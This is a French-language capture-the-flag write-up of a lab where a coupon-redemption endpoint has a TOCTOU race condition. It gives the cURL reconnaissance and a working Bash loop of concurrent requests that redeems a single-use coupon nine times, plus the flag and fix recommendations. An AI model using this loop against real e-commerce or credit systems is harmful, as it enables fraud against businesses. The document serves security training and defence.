# Write-up : PixelMart – Race Condition / TOCTOU – ThunderCipher

## 1. Présentation du challenge

- **Plateforme :** ThunderCipher
- **Challenge :** PixelMart
- **Catégorie :** Web Security / Race Condition
- **Difficulté :** À compléter
- **Vulnérabilité :** Race Condition – TOCTOU

L'objectif de ce laboratoire était d'exploiter une faiblesse dans le mécanisme de remboursement d'un coupon promotionnel.

Chaque nouvel utilisateur reçoit un coupon `WELCOME500` d'une valeur de 500 crédits, utilisable normalement une seule fois.

Le but était de contourner cette restriction afin d'obtenir suffisamment de crédits pour acheter le badge Elite, proposé à 2 000 crédits.

## 2. Environnement de travail

- Kali Linux
- VMware Workstation Pro
- OpenVPN
- cURL
- Bash

## 3. Connexion au laboratoire

Après avoir téléchargé le fichier de configuration VPN fourni par ThunderCipher, j'ai établi une connexion avec OpenVPN :

```bash
sudo openvpn --config ~/Téléchargements/thundercipher-vpn.ovpn
```

Une fois la connexion établie, j'ai vérifié l'interface réseau :

```bash
ip -br a
```

L'interface VPN `tun0` était active avec l'adresse IP `10.8.0.45`.

J'ai ensuite vérifié la route vers la machine cible :

```bash
ip route get 192.168.5.154
```

La route indiquait que le trafic passait bien par l'interface VPN.

## 4. Reconnaissance et découverte des endpoints

J'ai commencé par interroger le serveur Web avec cURL :

```bash
curl -i http://192.168.5.154/
```

Le serveur a retourné une réponse HTTP 200 OK avec une liste des endpoints disponibles :

| Méthode | Endpoint | Fonction |
|---|---|---|
| POST | `/register` | Création de compte |
| POST | `/login` | Authentification |
| POST | `/logout` | Déconnexion |
| GET | `/balance` | Consultation du solde |
| POST | `/redeem-coupon` | Utilisation du coupon |
| POST | `/buy-badge` | Achat du badge |
| GET | `/shop` | Consultation de la boutique |

### Consultation de la boutique

Pour identifier les articles disponibles et les promotions, j'ai exécuté :

```bash
curl -i http://192.168.5.154/shop
```

La réponse JSON indiquait notamment :

- Coupon : `WELCOME500`
- Valeur : 500 crédits
- Article : `PixelMart Elite Member Badge`
- Identifiant : `elite-badge`
- Prix : 2 000 crédits

Ces informations ont permis de définir l'objectif de l'exploitation.

## 5. Création et authentification d'un utilisateur

J'ai créé un premier compte pour comprendre le fonctionnement normal de l'application :

```bash
curl -i -X POST \
-H "Content-Type: application/json" \
-d '{"username":"cyberstudent01","password":"<mot_de_passe_de_test>"}' \
http://192.168.5.154/register
```

Après la création du compte, je me suis authentifié :

```bash
curl -i -c cookies.txt -X POST \
-H "Content-Type: application/json" \
-d '{"username":"cyberstudent01","password":"<mot_de_passe_de_test>"}' \
http://192.168.5.154/login
```

L'option `-c cookies.txt` permet d'enregistrer le cookie de session fourni par le serveur.

La consultation du solde s'effectue avec :

```bash
curl -s -b cookies.txt http://192.168.5.154/balance
```

Le compte disposait initialement de 0 crédit et d'un coupon `WELCOME500` non utilisé.

## 6. Analyse du fonctionnement normal

J'ai effectué une première tentative de remboursement classique :

```bash
curl -i -b cookies.txt -X POST \
-H "Content-Type: application/json" \
-d '{"code":"WELCOME500"}' \
http://192.168.5.154/redeem-coupon
```

Le serveur a retourné :

```json
{
  "message": "Coupon redeemed! 500 credits added.",
  "new_credit": 500
}
```

Après cette opération, le coupon était marqué comme utilisé (`used: 1`).

Cette première vérification a confirmé que le mécanisme de remboursement fonctionnait normalement pour une seule utilisation.

Cependant, le scénario du challenge mentionnait un délai d'environ 200 ms entre la vérification antifraude et le marquage du coupon comme utilisé.

Cette information constituait un indice important sur une éventuelle vulnérabilité de concurrence.

## 7. Identification de la vulnérabilité

La vulnérabilité recherchée est une **Race Condition**, également liée au problème **TOCTOU (Time Of Check To Time Of Use)**.

Le principe repose sur un décalage entre deux opérations :

1. Vérification de l'état du coupon.
2. Modification de son état et attribution des crédits.

Si plusieurs requêtes sont envoyées presque simultanément, elles peuvent vérifier que le coupon est encore inutilisé avant que le serveur ne termine la mise à jour.

Ainsi, plusieurs requêtes peuvent potentiellement obtenir une validation positive pour un même coupon.

Pour effectuer le test, j'ai créé un deuxième compte avec un coupon encore inutilisé.

## 8. Exploitation de la Race Condition

Après avoir créé et authentifié le deuxième utilisateur, j'ai vérifié son solde :

```bash
curl -s -b cookies2.txt http://192.168.5.154/balance
```

Le résultat confirmait que le compte possédait 0 crédit et que le coupon `WELCOME500` était encore disponible.

J'ai ensuite utilisé une boucle Bash pour envoyer dix requêtes simultanément vers l'endpoint `/redeem-coupon`.

### Commande utilisée

```bash
for i in $(seq 1 10); do
  curl -sS -b cookies2.txt \
  -H "Content-Type: application/json" \
  -d '{"code":"WELCOME500"}' \
  http://192.168.5.154/redeem-coupon > "race_$i.json" &
done

wait

for i in $(seq 1 10); do
  echo "===== Requête $i ====="
  cat "race_$i.json"
  echo
done
```

### Explication de la commande

- `seq 1 10` génère dix numéros correspondant aux dix requêtes.
- `curl` envoie les requêtes HTTP POST.
- `-b cookies2.txt` utilise la même session authentifiée.
- `-H` précise le type de contenu JSON.
- `-d` transmet le code du coupon.
- `&` lance chaque requête en arrière-plan.
- `wait` attend la fin de toutes les requêtes.
- Chaque réponse est enregistrée dans un fichier distinct.

### Résultats obtenus

Sur les dix requêtes envoyées :

- 9 requêtes ont retourné un message de succès.
- 1 requête a retourné `Coupon already used`.

Les réponses positives indiquaient que 500 crédits avaient été ajoutés à chaque opération validée.

L'exploitation a donc permis de contourner la restriction d'utilisation unique du coupon.

## 9. Vérification du solde final

Après l'exploitation, j'ai vérifié le solde du deuxième compte :

```bash
curl -s -b cookies2.txt http://192.168.5.154/balance
```

Résultat obtenu :

```json
{
  "coupons": [
    {
      "code": "WELCOME500",
      "used": 1
    }
  ],
  "credit": 4500,
  "username": "cyberstudent02"
}
```

Le compte disposait désormais de **4 500 crédits**, alors que le coupon avait une valeur initiale de seulement 500 crédits.

Cette différence confirme que plusieurs remboursements ont été acceptés malgré la restriction d'utilisation unique.

## 10. Achat du badge Elite et récupération du flag

Avec les 4 500 crédits obtenus, le solde était suffisant pour acheter le badge Elite, dont le prix était de 2 000 crédits.

L'achat a été effectué via l'endpoint :

```text
POST /buy-badge
```

Le serveur a confirmé la réussite de l'opération et retourné le flag :

```json
{
  "flag": "ThunderCipher{r4c3_c0nd1t10n_TOCTOU_cr3dits_stack3d}",
  "item": "elite-badge",
  "message": "Purchase successful! Welcome to PixelMart Elite!"
}
```

## 11. Flag obtenu

```text
ThunderCipher{r4c3_c0nd1t10n_TOCTOU_cr3dits_stack3d}
```

## 12. Analyse de sécurité et recommandations

Ce challenge illustre les risques liés à une mauvaise gestion des opérations concurrentes dans une application Web.

Le problème provient de l'absence de protection suffisante entre la vérification de l'état du coupon et l'attribution des crédits.

### Recommandations

- Utiliser des transactions en base de données pour garantir la cohérence des opérations.
- Effectuer une mise à jour conditionnelle et atomique du coupon.
- Mettre en place un mécanisme d'idempotence pour éviter les traitements multiples.
- Tester les opérations sensibles avec plusieurs requêtes simultanées.
- Vérifier systématiquement les règles métier côté serveur.

## 13. Conclusion

Ce laboratoire m'a permis de mettre en pratique l'exploitation d'une vulnérabilité de type Race Condition dans une application Web.

J'ai pu identifier les endpoints disponibles, analyser le fonctionnement du système de remboursement, comprendre le mécanisme TOCTOU et exploiter la fenêtre de concurrence en envoyant plusieurs requêtes HTTP simultanément.

Cette exploitation m'a permis d'obtenir 4 500 crédits avec un coupon normalement limité à 500 crédits, puis d'acheter le badge Elite afin de récupérer le flag.

### Compétences et outils mobilisés

- Reconnaissance d'API REST.
- Analyse des réponses HTTP et JSON.
- Utilisation de cURL.
- Gestion des cookies et des sessions HTTP.
- Automatisation avec Bash.
- Exploitation de Race Conditions.
- Compréhension du principe TOCTOU.
- Analyse de logique métier et recommandations de sécurité.

**Challenge résolu avec succès !**
